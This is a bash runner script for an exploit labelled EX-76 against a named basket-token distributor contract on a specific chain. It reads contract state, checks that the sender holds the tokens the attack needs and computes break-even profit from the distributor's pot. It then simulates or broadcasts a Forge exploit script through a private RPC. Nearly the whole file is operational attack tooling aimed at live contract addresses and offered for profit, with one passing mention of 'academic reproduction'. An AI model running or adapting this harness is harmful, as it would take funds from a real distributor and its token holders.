#!/usr/bin/env bash
# EX-76 Vimen BasketDistributor paginated-snapshot double count (Robinhood Chain, chainId 4663).
# VERDICT: NO-GO NOW (pot $0.145571 < break-even ~$1.45 fee-only / ~$3+ all-in); trigger is agent-only rebalance.
# Default: preflight + dry-run. Broadcast requires --broadcast AND CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX76.
set -euo pipefail
cd "$(dirname "$0")"
MODE="dry-run"
if [ "${1:-}" = "--broadcast" ]; then MODE="broadcast"; fi
if [ "${1:-}" != "" ] && [ "${1:-}" != "--broadcast" ]; then echo "usage: $0 [--broadcast]"; exit 2; fi

: "${RPC_URL:?set RPC_URL (Robinhood Chain chain id 4663 RPC)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY in env (never echo or store)}"
MIN_POT_USDG="${MIN_POT_USDG:-3000000}"       # $3.00 (6 decimals); conservative all-in guard
MIN_PROFIT_USDG="${MIN_PROFIT_USDG:-100000}"  # $0.10
MIN_ETH_WEI="${MIN_ETH_WEI:-500000000000000}" # 0.0005 ETH gas float

USDG6=0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168
VMAG=0x39b3B771D6fAbF4eFD775Ae090AfDdf14f82520F
VDIST=0x6B67aa113f9668F926FFE1AcD63E25F32B80Ee93
H=0x0a130D1b00aeCb498ad85dA19f60943cA62d0437
GROSS=3009027081243731194

CHAIN_ID=$(cast chain-id --rpc-url "$RPC_URL")
[ "$CHAIN_ID" = "4663" ] || { echo "ABORT: chain id $CHAIN_ID != 4663"; exit 1; }
SENDER=$(cast wallet address --private-key "$PRIVATE_KEY")
BLOCK=$(cast block-number --rpc-url "$RPC_URL")

POT=$(cast call "$USDG6" "balanceOf(address)(uint256)" "$VDIST" --rpc-url "$RPC_URL" | awk '{print $1}')
PHASE=$(cast call "$VDIST" "phase()(uint8)" --rpc-url "$RPC_URL" | awk '{print $1}')
CAN_START=$(cast call "$VDIST" "canStart()(bool)" --rpc-url "$RPC_URL" | awk '{print $1}')
BASKET=$(cast call "$VDIST" "basket()(address)" --rpc-url "$RPC_URL" | awk '{print $1}')
DIST_USDG=$(cast call "$VDIST" "usdg()(address)" --rpc-url "$RPC_URL" | awk '{print $1}')
NEXT=$(cast call "$VDIST" "nextDistribution()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
HC=$(cast call "$VMAG" "holderCount()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
H0=$(cast call "$VMAG" "holderAt(uint256)(address)" 0 --rpc-url "$RPC_URL" | awk '{print $1}')
EXH=$(cast call "$VDIST" "excluded(address)(bool)" "$H" --rpc-url "$RPC_URL" | awk '{print $1}')
VMAG_DIST=$(cast call "$VMAG" "distributor()(address)" --rpc-url "$RPC_URL" | awk '{print $1}')
NAV=$(cast call "$VMAG" "nav18()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
SUPPLY=$(cast call "$VMAG" "totalSupply()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
FEEBPS=$(cast call "$VMAG" "mintFeeBps()(uint16)" --rpc-url "$RPC_URL" | awk '{print $1}')
MIN_SHARE=$(cast call "$VMAG" "minShareBalance()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
SENDER_ETH=$(cast balance "$SENDER" --rpc-url "$RPC_URL")

echo "PREFLIGHT chain=$CHAIN_ID block=$BLOCK sender=$SENDER"
echo "PREFLIGHT vdist=$VDIST usdg=$USDG6 vmag=$VMAG potRaw=$POT (\$$(python3 -c "print(f'{$POT/1e6:.6f}')")) phase=$PHASE canStart=$CAN_START nextDistribution=$NEXT"
echo "PREFLIGHT holderCount=$HC holder0=$H0 excludedH=$EXH vmagsdist=$VMAG_DIST mintFeeBps=$FEEBPS minShareBalance=$MIN_SHARE"
echo "PREFLIGHT nav18=$NAV totalSupply=$SUPPLY senderEth=$SENDER_ETH minPot=$MIN_POT_USDG minProfit=$MIN_PROFIT_USDG"

[ "$BASKET" = "$VMAG" ] || { echo "ABORT: distributor.basket != VMAG"; exit 1; }
[ "$DIST_USDG" = "$USDG6" ] || { echo "ABORT: distributor.usdg != canonical USDG6"; exit 1; }
[ "$VMAG_DIST" = "$VDIST" ] || { echo "ABORT: VMAG.distributor != VDIST"; exit 1; }
[ "$PHASE" = "0" ] || { echo "ABORT: distributor phase != Idle(0)"; exit 1; }
[ "$CAN_START" = "true" ] || { echo "ABORT: canStart=false"; exit 1; }
[ "$HC" = "1" ] || { echo "ABORT: holderCount $HC != 1 (registry changed; exploit ordering stale)"; exit 1; }
[ "$H0" = "$H" ] || { echo "ABORT: holderAt(0) $H0 != expected H"; exit 1; }
[ "$EXH" = "false" ] || { echo "ABORT: H is excluded"; exit 1; }
[ "$FEEBPS" = "30" ] || { echo "ABORT: mintFeeBps $FEEBPS != 30"; exit 1; }
[ "$MIN_SHARE" = "1000000000000000000" ] || { echo "ABORT: minShareBalance != 1e18"; exit 1; }
[ "$POT" -ge "$MIN_POT_USDG" ] || { echo "ABORT: pot $POT raw (\$$(python3 -c "print(f'{$POT/1e6:.6f}')")) < MIN_POT_USDG $MIN_POT_USDG raw. NO-GO: fee-only break-even ~\$1.45; all-in ~\$3+. Override only for academic reproduction."; exit 1; }
[ "$SENDER_ETH" -ge "$MIN_ETH_WEI" ] || { echo "ABORT: sender ETH $SENDER_ETH < $MIN_ETH_WEI wei gas float"; exit 1; }

# Required constituents for 3.009027081243731194 gross VMAG
REQ=$(cast call "$VMAG" "getRequiredUnits(uint256)(address[],uint256[])" "$GROSS" --rpc-url "$RPC_URL")
echo "$REQ" | python3 -c '
import sys,re
lines=[l.strip() for l in sys.stdin if l.strip()]
toks=re.findall(r"0x[0-9a-fA-F]{40}", lines[0])
amts=[int(x) for x in re.findall(r"^\s*(\d+)", lines[1].replace("[","").split(",")[0])] if False else []
# robust: split second line on commas, take leading integer of each element
second=lines[1].strip().strip("[]")
for part in second.split(","):
    m=re.match(r"\s*(\d+)", part)
    amts.append(int(m.group(1)) if m else 0)
for t,a in zip(toks,amts):
    print(t,a)
' > /tmp/ex76_req.txt
FAIL=0
while read -r TOK AMT; do
  [ -n "$TOK" ] || continue
  BAL=$(cast call "$TOK" "balanceOf(address)(uint256)" "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')
  echo "REQ token=$TOK required=$AMT senderBalance=$BAL"
  if [ "$BAL" -lt "$AMT" ]; then FAIL=1; fi
done < /tmp/ex76_req.txt
rm -f /tmp/ex76_req.txt
[ "$FAIL" = "0" ] || { echo "ABORT: sender lacks one or more VMAG constituent tokens for 3 net VMAG ($GROSS gross); acquire constituents first"; exit 1; }

# Fee / break-even summary at current state
python3 - "$NAV" "$SUPPLY" "$POT" <<'PY'
import sys
nav=int(sys.argv[1]); sup=int(sys.argv[2]); pot=int(sys.argv[3])
if sup>0:
    nav_per=nav/sup
    fee=9027081243731193
    fee_usd=fee*nav_per/1e18
    print(f"ECON nav_per_vmag_usd={nav_per:.6f} mint_fee_usd={fee_usd:.6f} pot_usd={pot/1e6:.6f} fee_only_breakeven_pot_usd={fee_usd/(4/8.985):.6f}")
PY
cat <<'WARN'
WARNING (NO-GO NOW): VMAG distributor USDG pot must clear ~$1.45 fee-only (and ~$3+ all-in with constituent
swap fees + ~$0.145 gas). Current trigger is an agent-only BasketToken2.rebalance sweep, NOT permissionless.
This script aborts unless pot >= MIN_POT_USDG (default $3.00) and sender holds all 7 constituents.
WARN

if [ "$MODE" = "broadcast" ]; then
  [ "${CONFIRM_BROADCAST:-NO}" = "YES_I_UNDERSTAND_EX76" ] || { echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX76"; exit 1; }
  PRIVATE_RPC_URL="${PRIVATE_RPC_URL:-$RPC_URL}"
  echo "BROADCASTING via $PRIVATE_RPC_URL (Robinhood has no public mempool; sequencer FIFO)."
  forge script script/Exploit.s.sol:Exploit --fork-url "$RPC_URL" --rpc-url "$PRIVATE_RPC_URL" --sender "$SENDER" --broadcast -vvvv
else
  echo "DRY-RUN (no broadcast). Forge simulation on fork:"
  forge script script/Exploit.s.sol:Exploit --fork-url "$RPC_URL" --sender "$SENDER" -vvvv
fi
